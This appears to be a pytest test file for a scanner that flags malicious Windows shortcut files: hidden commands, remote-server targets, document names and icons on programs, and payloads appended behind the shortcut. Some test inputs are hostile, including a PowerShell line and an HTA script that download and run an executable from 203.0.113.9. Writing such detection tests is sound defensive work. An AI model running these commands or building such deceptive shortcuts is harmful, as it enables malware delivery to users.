"""CR-54: what a Windows shortcut starts, and what it hides from the person who opens it. Many
attacks begin with one, and only a search for a few words looked at it: a command behind four
hundred blanks, a program on somebody's server or a library beside the shortcut read `Clean`,
and an administrator's own shortcuts read `High`. The examples are inert (tests/lnk_examples.py)."""

import io
import json
import struct
import time
import zipfile
from pathlib import Path

import pytest

import RansomwareScanner as RS
from api.server import _ScanService
from core.outputs import alert_payload
from detectors import shortcuts
from detectors.scoring import ScoringMatrix
from detectors.script_analysis import ScriptAnalyzer
from detectors.shortcuts import INTERNET, MAX_SHOWN, PACKED, STARTUP, ShortcutAnalyzer, servers
from engine.report import FINDING_SECTIONS
from tests import lnk_builder as lnk
from tests.helpers import make_pe
from tests.lnk_builder import shortcut
from tests.lnk_examples import (
    ACROBAT,
    ATTACK_COMMANDS,
    ATTACK_TRICKS,
    BESIDE,
    CMD,
    ODD_FROM_OUTSIDE,
    ORDINARY_COMMANDS,
    ORDINARY_SHORTCUTS,
    PS,
    SYS,
    line,
)
from tests.test_scanner_integration import _config

STRONG = ("High", "Critical")


@pytest.fixture(scope="module")
def scan(tmp_path_factory):
    root = tmp_path_factory.mktemp("shortcuts")
    scanner = RS.RansomwareScanner(_config(root, isolate_scans=False))

    def _scan(data, name="Invoice.lnk", mark=""):
        path = root / "scan" / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
        # where Windows notes that a file came from the internet; elsewhere a file of that name
        note = Path(f"{path}:Zone.Identifier")
        if mark:
            note.write_bytes(mark.encode("ascii"))
        try:
            return scanner.scan_file(str(path))
        finally:
            note.unlink(missing_ok=True)
            path.unlink()
    return _scan


def judge(data, name="", origin=""):
    return ShortcutAnalyzer(ScriptAnalyzer()).analyze_file("unused", data, name, origin)


def points(result):
    return {c["indicator"]: c["points"] for c in result["score_breakdown"]["contributions"]}


def packed_in_zip(files):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        for name, data in files.items():
            z.writestr(name, data)
    return out.getvalue()


# ------------------------------------------------------- the whole program
@pytest.mark.parametrize("name", ATTACK_COMMANDS)
def test_a_command_that_attacks_use(scan, name):
    result = scan(line(ATTACK_COMMANDS[name]))
    assert result["verdict"] in STRONG, points(result)
    assert result["scan_status"] == "complete"


@pytest.mark.parametrize("sign, name", [(sign, name) for sign, files in ATTACK_TRICKS.items() for name in files])
def test_a_shortcut_that_hides_something(scan, sign, name):
    result = scan(ATTACK_TRICKS[sign][name])
    assert sign in result["scan_results"]["shortcut"]["signs"]
    assert result["verdict"] in STRONG, points(result)


@pytest.mark.parametrize("name", ORDINARY_COMMANDS)
def test_the_command_of_an_ordinary_shortcut(scan, name):
    result = scan(line(ORDINARY_COMMANDS[name]), "Tool.lnk")
    assert result["verdict"] == "Clean", points(result)
    assert result["scan_results"]["shortcut"]["signs"] == {} and result["scan_status"] == "complete"


@pytest.mark.parametrize("name", ORDINARY_SHORTCUTS)
def test_an_ordinary_shortcut(scan, name):
    result = scan(ORDINARY_SHORTCUTS[name], name)
    assert result["verdict"] == "Clean", points(result)
    assert result["scan_results"]["shortcut"]["signs"] == {} and result["scan_status"] == "complete"


# ------------------------------------------------------- names
@pytest.mark.parametrize("name, data, false_name", [
    ("Invoice.pdf.lnk", shortcut(CMD, "/c data\\a.cmd"), True),
    ("Contract.docx .lnk", shortcut(SYS + "mshta.exe", "C:\\Work\\a.hta"), True),
    ("Photo.jpg.lnk", shortcut("C:\\Work\\setup.exe"), True),
    ("Invoice" + chr(0x202E) + ".pdf.lnk", shortcut(CMD, "/c data\\a.cmd"), True),
    # Windows' own note of a document that was opened, and a document given to its program
    ("Invoice.pdf.lnk", shortcut("C:\\Docs\\Invoice.pdf"), False),
    ("Invoice.pdf.lnk", shortcut("C:\\Windows\\explorer.exe", "\"C:\\Docs\\Invoice.pdf\""), False),
    ("app-2.0.lnk", shortcut("C:\\Work\\setup.exe"), False),
], ids=["cmd", "mshta", "program", "turned around", "document", "explorer", "version"])
def test_a_name_that_is_not_true(name, data, false_name):
    assert ("deceives" in judge(data, name).signs) is false_name


# ------------------------------------------------------- what lies beside it
def test_a_script_beside_the_shortcut(scan):
    """Portable programs are started so, too: alone it says little, in an archive or a disk
    image the shortcut and its script came together."""
    script = shortcut(SYS + "wscript.exe", ".\\data\\run.vbs")
    alone = scan(script)
    assert alone["verdict"] == "Low" and points(alone) == {"shortcut_trick": 15}
    together = scan(packed_in_zip({"Invoice.lnk": script, "data/run.vbs": b"' nothing\r\n"}), "Invoice.zip")
    assert together["verdict"] == "High" and "archive_member:shortcut_trick" in points(together)


def test_the_relative_path_counts_where_the_target_cannot_be_found():
    beside = shortcut("C:\\Users\\anna\\Desktop\\tidy.vbs", relative=".\\tidy.vbs")
    assert judge(beside).signs == {}
    assert set(judge(beside, origin=PACKED).signs) == {"came_along"}
    assert set(judge(shortcut(relative="data\\tidy.vbs")).signs) == {"script_beside"}
    assert judge(shortcut("C:\\Tools\\tidy.vbs", relative="..\\..\\Tools\\tidy.vbs"), origin=PACKED).signs == {}


def test_an_archive_behind_the_shortcut_is_unpacked(scan):
    inside = packed_in_zip({"a.ps1": b"iwr http://203.0.113.9/a.exe -OutFile $env:TEMP\\a.exe; & $env:TEMP\\a.exe"})
    result = scan(shortcut(PS, "-c \"tar -xf Invoice.lnk\"", behind=inside))
    assert "hidden_payload" in result["scan_results"]["shortcut"]["signs"]
    assert "embedded_member:archive_member:script_behaviour" in points(result)
    ordinary = scan(shortcut("C:\\Work\\a.txt"))
    assert "embedded" not in ordinary["scan_results"]


# ------------------------------------------------------- where it came from (CR-55)
@pytest.mark.parametrize("sign, name", [(sign, name) for sign, files in ODD_FROM_OUTSIDE.items() for name in files])
def test_what_is_ordinary_on_the_own_computer_is_odd_from_outside(scan, sign, name):
    """A program in a folder for temporary files, or on a server with a public number, as whole
    universities have them: who made the shortcut here knows it. Nobody else would send one."""
    data = ODD_FROM_OUTSIDE[sign][name]
    own = scan(data, "Tool.lnk")
    assert own["verdict"] == "Clean" and own["scan_status"] == "complete", points(own)
    found = own["scan_results"]["shortcut"]
    assert found["signs"] == {} and found["notes"] and found["notes"][0] in found["detail"]
    for origin in (PACKED, INTERNET, STARTUP):
        result = judge(data, origin=origin)
        assert set(result.signs) == {sign} and result.notes == [], origin
    assert scan(packed_in_zip({"Invoice.lnk": data}), "Invoice.zip")["verdict"] in STRONG


@pytest.mark.parametrize("place, mark, odd", [
    ("Tool.lnk", "", False),
    ("Tool.lnk", "[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=C:\\Users\\anna\\Downloads\\a.zip\r\n", True),
    ("Tool.lnk", "[ZoneTransfer]\r\nZoneId=4\r\n", True),
    ("Tool.lnk", "[ZoneTransfer]\r\nZoneId=1\r\n", False),              # the network of the company
    ("Tool.lnk", "[ZoneTransfer]\r\nZoneId=2\r\n", False),              # a site that the user trusts
    ("Tool.lnk", "[ZoneTransfer]\r\nHostUrl=https://example.com/?ZoneId=3\r\n", False),
    ("Tool.lnk", "\0" * 5000, False),
    ("Downloads/a/Tool.lnk", "", True),                                  # many unpackers lose the mark
    ("Start Menu/Programs/Startup/Tool.lnk", "", True),                  # it starts with every login
    ("Start Menu/Programs/Tool.lnk", "", False),
])
def test_where_a_shortcut_came_from(scan, place, mark, odd):
    for data in (ODD_FROM_OUTSIDE["odd_place"]["shared folder"], ODD_FROM_OUTSIDE["remote"]["program"]):
        assert scan(data, place, mark)["verdict"] == ("High" if odd else "Clean")


@pytest.mark.parametrize("isolate", [False, True], ids=["this process", "a process of its own"])
def test_what_is_sent_to_the_service_came_from_outside(tmp_path, isolate):
    path = tmp_path / "Tool.lnk"
    path.write_bytes(ODD_FROM_OUTSIDE["odd_place"]["shared folder"])
    service = _ScanService(_config(tmp_path), isolate=isolate)
    assert service.scan(str(path), "Tool.lnk")["verdict"] == "High"
    assert RS.RansomwareScanner(_config(tmp_path, isolate_scans=False)).scan_file(str(path))["verdict"] == "Clean"


APP = {"App/App.exe": make_pe(), "App/run.bat": b"@echo off\r\nApp.exe\r\n", "App/readme.txt": b"Start App.exe.\r\n"}


@pytest.mark.parametrize("link", [
    shortcut("D:\\Tools\\App\\App.exe", relative=".\\App\\App.exe"),
    shortcut("D:\\Tools\\App\\App.exe", "/portable .\\App\\settings.js", relative=".\\App\\App.exe"),
    shortcut("D:\\Tools\\App\\App.exe", relative=".\\App\\App.exe", icon="D:\\Tools\\App\\pdf.ico"),
    shortcut("D:\\Tools\\App\\run.bat", relative=".\\App\\run.bat"),
    shortcut(CMD, "/c start \"\" \"App\\App.exe\"", show=7),
    shortcut("C:\\Windows\\explorer.exe", "\"App\\App.exe\""),
    shortcut("C:\\Users\\build\\AppData\\Local\\Temp\\out\\App\\App.exe", relative=".\\App\\App.exe"),
    shortcut("C:\\Users\\Public\\App.exe", relative=".\\App.exe"),
], ids=["program", "with a script for it", "own icon", "batch file", "cmd", "explorer", "built in Temp", "built in Public"])
def test_a_portable_program_with_its_shortcut_in_one_archive(scan, link):
    """The shortcut adds nothing to what the archive says without it."""
    alone, both = scan(packed_in_zip(APP), "App.zip"), scan(packed_in_zip({"App.lnk": link, **APP}), "App.zip")
    assert points(both) == points(alone) and both["verdict"] == alone["verdict"]
    assert judge(link, origin=PACKED).signs == {}


@pytest.mark.parametrize("link", [
    shortcut(CMD, "/c App\\run.bat"),
    shortcut(CMD, "/c start App\\App.exe & App\\run.vbs"),
    shortcut(CMD, "/c start \"\" pcalua -a App\\App.exe"),
    shortcut("C:\\Windows\\explorer.exe", "App\\run.js"),
    shortcut(PS, "-c \"start App\\App.exe\""),
    shortcut("D:\\Tools\\App\\run.js", relative=".\\App\\run.js"),
    shortcut("D:\\Tools\\App\\App.scr", relative=".\\App\\App.scr"),
], ids=["batch file by cmd", "script as well", "helper of Windows", "script by explorer", "PowerShell", "script", "screen saver"])
def test_other_ways_to_start_what_came_along(link):
    assert set(judge(link, origin=PACKED).signs) == {"came_along"}


@pytest.mark.parametrize("target, relative, icon, origin, odd", [
    ("D:\\x\\data\\setup.exe", ".\\data\\setup.exe", ACROBAT, PACKED, True),
    ("D:\\x\\data\\setup.exe", ".\\data\\setup.exe", ACROBAT, INTERNET, True),
    ("D:\\x\\data\\setup.exe", ".\\data\\setup.exe", "D:\\x\\Invoice.pdf", PACKED, True),
    ("C:\\Users\\Public\\a.exe", "", ACROBAT, "", True),
    ("\\\\203.0.113.9\\share\\Invoice.exe", "", ACROBAT, "", True),
    # a reader of its own, one that is installed, and a portable program on this computer
    ("D:\\x\\PDF\\pdfview.exe", ".\\PDF\\pdfview.exe", "D:\\x\\PDF\\pdfview.exe", PACKED, False),
    (ACROBAT, "", ACROBAT, PACKED, False),
    ("D:\\x\\data\\setup.exe", ".\\data\\setup.exe", ACROBAT, "", False),
    ("\\\\203.0.113.9\\documents", "", ACROBAT, "", False),
])
def test_a_program_with_the_icon_of_a_document(target, relative, icon, origin, odd):
    assert ("deceives" in judge(shortcut(target, relative=relative, icon=icon), origin=origin).signs) is odd


# ------------------------------------------------------- servers
@pytest.mark.parametrize("text, expected", [
    ("\\\\203.0.113.9\\share\\a.exe", [("203.0.113.9", True)]),
    ("\\\\203.0.113.9\\share", [("203.0.113.9", False)]),
    ("\\\\3405803785\\share\\a.exe", [("3405803785", True)]),
    ("\\\\2001-db8--9.ipv6-literal.net\\share\\a.exe", [("2001-db8--9.ipv6-literal.net", True)]),
    ("file://203.0.113.9/share/a.exe", [("203.0.113.9", True)]),
    ("\\\\files.example.net@SSL@443\\DavWWWRoot\\a.dll", [("files.example.net@SSL@443", True)]),
    # a company, a storage at home, a web address, this computer
    ("\\\\fileserver\\apps\\a.exe", []), ("\\\\files.corp.example.com\\apps\\a.exe", []),
    ("\\\\192.168.1.10\\public\\a.exe", []), ("\\\\10.0.0.5\\c$\\a.exe", []), ("\\\\172.20.1.1\\a\\a.exe", []),
    ("\\\\contoso.sharepoint.com@SSL\\DavWWWRoot\\sites\\team", []),
    ("https://203.0.113.9/a.exe", []), ("\\\\?\\C:\\a.exe", []), ("\\\\.\\pipe\\a.exe", []),
])
def test_whose_server_it_is(text, expected):
    assert list(servers(text)) == expected


def test_a_server_in_an_item_of_its_own():
    """Windows takes the server from one item and the shared folder from the next."""
    network, program = b"\x1f\x58" + lnk.NETWORK, lnk.entry("a.exe")
    hidden = judge(shortcut(listed=[network, lnk.server("203.0.113.5"), lnk.share("docs"), program], info=""), origin=PACKED)
    assert hidden.target == "\\\\203.0.113.5\\docs\\a.exe" and "remote" in hidden.signs
    two = judge(shortcut(listed=[network, lnk.server("203.0.113.5"), lnk.share("\\\\fileserver\\docs"), program], info=""), origin=PACKED)
    assert two.target == "\\\\fileserver\\docs\\a.exe" and "remote" in two.signs


def test_the_icon_of_the_program_on_the_same_server_says_nothing_more():
    target = "\\\\203.0.113.9\\documents"
    assert set(judge(shortcut(target, icon=target + "\\a.ico"), origin=PACKED).signs) == {"remote_folder"}
    assert set(judge(shortcut(target, icon="\\\\198.51.100.7\\a\\a.ico"), origin=PACKED).signs) == {"remote_folder", "remote"}
    assert set(judge(shortcut(target, icon="\\\\198.51.100.7\\a\\a.ico")).signs) == {"remote"}


# ------------------------------------------------------- targets that differ
def test_a_whole_path_below_a_root_that_is_not_known():
    odd = judge(shortcut(listed=[lnk.root(b"\x99" * 16), lnk.entry("Windows\\System32\\cmd.exe")], info="", arguments=BESIDE))
    assert any("a whole path stands" in text for text in odd.signs["deceives"])


def test_places_that_name_the_same_file_in_different_ways():
    """A short name, a variable, a letter that the old code page lost, the icon of Windows Installer."""
    same = [shortcut("C:\\Program Files\\App\\application.exe", info="C:\\PROGRA~1\\App\\APPLIC~1.EXE"),
            shortcut("C:\\Windows\\System32\\cmd.exe", "/c dir", variable="%comspec%"),
            shortcut("C:\\\u0444\u0430\u0439\u043b.exe", info="C:\\????.exe"),
            shortcut("C:\\Windows\\Installer\\{90160000-0011-0000-1000-0000000FF1CE}\\wordicon.exe",
                     variable="C:\\Program Files\\Office\\winword.exe")]
    assert [judge(data).signs for data in same] == [{}] * len(same)
    way = judge(shortcut("C:\\Tools\\a.exe", relative="..\\..\\Tools\\a.exe"))
    assert way.target == "C:\\Tools\\a.exe" and way.others == []
    assert judge(shortcut("C:\\Tools\\a.exe", relative="..\\Work\\a.exe")).others == ["..\\Work\\a.exe"]
    two = judge(shortcut("C:\\Reports\\Invoice.pdf", "/c a.bat", info=CMD))
    assert two.target == "C:\\Reports\\Invoice.pdf" and two.others == [CMD]
    assert two.signs["deceives"] == ["it names different targets: invoice.pdf, cmd.exe"]


def test_the_folder_of_the_user_is_written_as_a_number():
    listed = [lnk.root(lnk.USER_FOLDER), lnk.entry_of_user_folder("AppData"), lnk.entry("Local", True),
              lnk.entry("Temp", True), lnk.entry("a.exe")]
    full = "C:\\Users\\anna\\AppData\\Local\\Temp\\a.exe"
    alone, both = (judge(shortcut(listed=listed, info=info), origin=PACKED) for info in ("", full))
    assert alone.target == "%USERPROFILE%\\AppData\\Local\\Temp\\a.exe" and set(alone.signs) == {"odd_place"}
    assert (both.target, both.others) == (full, []) and len(both.signs["odd_place"]) == 1
    elsewhere = judge(shortcut(listed=listed, info="C:\\Work\\AppData\\Local\\Temp\\a.exe"))
    assert elsewhere.target == alone.target and len(elsewhere.others) == 1


@pytest.mark.parametrize("full, one", [
    ("C:\\Users\\anna\\Desktop\\App\\a.exe", True),
    ("C:\\Users\\anna\\OneDrive\\Desktop\\App\\a.exe", True),       # moved to OneDrive, to a disk, to a server
    ("D:\\Bureau\\App\\a.exe", True),
    ("\\\\fileserver\\home\\anna\\Desktop\\App\\a.exe", True),
    ("C:\\Program Files\\App\\a.exe", False),                    # no folder of a user is there
    ("C:\\Users\\anna\\Desktop\\App\\b.exe", False),
])
def test_the_desktop_is_written_as_a_number_and_may_have_been_moved(full, one):
    listed = [lnk.root(lnk.DESKTOP), lnk.entry("App", True), lnk.entry("a.exe")]
    alone, both = judge(shortcut(listed=listed, info="")), judge(shortcut(listed=listed, info=full))
    assert alone.target == "%USERPROFILE%\\Desktop\\App\\a.exe" and not alone.signs
    assert [both.target, *both.others] == ([full] if one else [alone.target, full])


@pytest.mark.parametrize("arguments, signs", [
    ("shell32.dll,Control_RunDLL desk.cpl", set()),
    ("-sta {fcc2867c-69ea-4d85-8058-7c214e611c97}", set()),      # a class of an installed program
    ("C:\\Program Files\\App\\a.dll,Start", set()),
    ("\"C:\\Program Files\\App\\a.dll\",Start", set()),
    ("a.dll,Start", {"odd_place"}),
    (".\\shell32.dll,Start", {"odd_place"}),                       # it has the name of Windows' own
    ("C:\\Work\\notes.txt,Start", {"odd_place"}),
])
def test_what_rundll32_loads(arguments, signs):
    result = judge(shortcut(SYS + "rundll32.exe", arguments))
    assert set(result.signs) == signs
    if not signs:
        assert result.script.categories == {}
    assert judge(shortcut(SYS + "rundll32.exe", "a.dll,Start", folder="C:\\Program Files\\App")).signs == {}


def test_a_page_behind_the_shortcut_is_read_as_the_program_that_mshta_makes_of_it(scan):
    page = b"<html><script>new ActiveXObject('WScript.Shell').Run('cmd /c iwr http://203.0.113.9/a.exe')</script>"
    result = scan(shortcut(SYS + "mshta.exe", "%cd%\\Invoice.lnk", behind=page))
    assert result["scan_results"]["embedded"]["members"][0]["name"] == "behind_the_shortcut.hta"
    assert "embedded_member:script_behaviour" in points(result)


# ------------------------------------------------------- results and reports
def test_the_script_check_says_what_it_found(scan):
    result = scan(line(ATTACK_COMMANDS["library copied and loaded"]))
    found = result["scan_results"]["script_analysis"]
    assert found["behaviour"] and "no download" not in found["detail"] and "dropper" in found["detail"]


def test_the_report_names_the_trick_and_no_address_can_be_opened(scan):
    page = [lnk.root(lnk.INTERNET), lnk.address("http://203.0.113.9/a.hta")]
    result = scan(shortcut(listed=page, info="", arguments=" " * 300 + "a"))
    [shown] = [one for section in FINDING_SECTIONS for one in section(result["scan_results"]) if "[Shortcut]" in one]
    assert "300 blanks push its command out of sight" in shown and "hxxp://203.0.113[.]9/a.hta" in shown
    assert "http://203.0.113.9" not in shown
    assert not any("[Shortcut]" in one for section in FINDING_SECTIONS
                   for one in section(scan(shortcut("C:\\Work\\a.txt"))["scan_results"]))


def test_what_a_shortcut_passes_on_stays_out_of_reasons_and_alerts(scan):
    """The arguments can hold a password. They are in the result on this computer, never in a reason."""
    result = scan(shortcut(CMD, " " * 300 + "/c net use z: \\\\203.0.113.9@80\\a /user:anna SECRET-1234"))
    assert "SECRET-1234" in result["scan_results"]["shortcut"]["arguments"]
    assert result["verdict"] in STRONG
    assert "SECRET-1234" not in json.dumps(result["score_breakdown"]) + json.dumps(alert_payload(result))


def test_what_is_shown_is_short_and_visible():
    result = judge(shortcut(CMD, "/c echo " + chr(0x202E) + "\x07" + "x" * 5000)).as_dict()
    assert result["arguments"].startswith("/c echo [U+202E][U+0007]xxx")
    assert len(result["arguments"]) <= MAX_SHOWN + 20 and len(result["detail"]) <= 601


@pytest.mark.parametrize("data, status", [
    (shortcut("C:\\Program Files\\App\\app.exe", "/start")[:-8], "partial"),         # it ends in the middle
    (shortcut(listed=[lnk.root(), b"\x99" * 30], info=""), "partial"),               # a target nobody can read
    (shortcut("C:\\Program Files\\App\\app.exe", "/start")[:0x4B], "unsupported"),   # no whole header
    (shortcut("C:\\Program Files\\App\\app.exe", "/start"), "complete"),
], ids=["cut short", "unknown target", "half a header", "whole"])
def test_a_shortcut_that_was_not_read_never_reads_complete(scan, data, status):
    assert scan(data, "App.lnk")["scan_status"] == status


def test_the_points_of_the_signs():
    def score(*signs):
        return ScoringMatrix().score({"shortcut": {"signs": {sign: ["x"] for sign in signs}}}).risk_score

    assert (score("remote"), score("remote", "deceives"), score("carries_data"), score("unheard_of")) == (65, 73, 45, 0)
    known = ScoringMatrix().W_SHORTCUT
    assert set(known) == {shortcuts.HIDDEN_PAYLOAD, shortcuts.REMOTE, shortcuts.DECEIVES, shortcuts.ODD_PLACE,
                          shortcuts.CARRIES, shortcuts.CAME_ALONG, shortcuts.REMOTE_FOLDER, shortcuts.SCRIPT_BESIDE}


# ------------------------------------------------------- hostile files
# pytest puts the name of a test in the environment, where Windows allows 32,767 characters
@pytest.mark.parametrize("arguments", [
    " " * 65_535, "\"" * 65_535, "a.lnk " * 10_000, "\\\\a@" * 16_000, "%temp%\\" * 9000, "/x " * 21_000,
    "_\\" * 32_000, "rundll32 " * 7000, "findstr " * 8000, "copy %temp%\\a.exe&" * 3500, "msiexec http:" * 5000,
    "/s:" * 21_000, "for /f (" * 8000, "\\\\1.1.1.1 " * 6500, ".lnk\"" * 13_000, "x:1 kb " * 9000],
    ids=lambda text: ascii(text[:9]))
def test_long_arguments_take_little_time(arguments):
    started = time.monotonic()
    judge(shortcut(CMD, arguments, variable=("C:\\a.exe", "C:\\b.exe"), name=arguments, relative=arguments,
                   icon=arguments, folder=arguments), "a.pdf.lnk", origin=PACKED)
    judge(shortcut(SYS + "rundll32.exe", arguments))
    assert time.monotonic() - started < 20


def test_many_blocks_and_a_large_list_take_little_time():
    many = [lnk.root(), lnk.volume(), *[lnk.entry(f"folder{n}", True) for n in range(700)], lnk.entry("a.exe")]
    started = time.monotonic()
    result = judge(shortcut(listed=many, info="", arguments=BESIDE,
                            blocks=b"".join(lnk.path_block("C:\\" + "a\\" * 120 + f"{n}.exe") for n in range(8))
                            + struct.pack("<II", 60_000, 0xA00000FF) + b"x" * 59_992))
    assert "hidden_payload" not in result.signs and "carries_data" in result.signs
    assert time.monotonic() - started < 20
